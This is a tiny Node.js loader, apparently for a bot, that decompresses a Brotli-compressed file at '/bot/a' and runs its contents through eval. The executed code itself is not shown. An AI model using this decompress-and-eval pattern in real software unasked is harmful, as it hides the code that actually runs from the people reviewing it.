[o,q]=['fs','zlib'].map(require)
F=q.brotliDecompressSync(o.readFileSync('/bot/a'))
eval(`${F}`)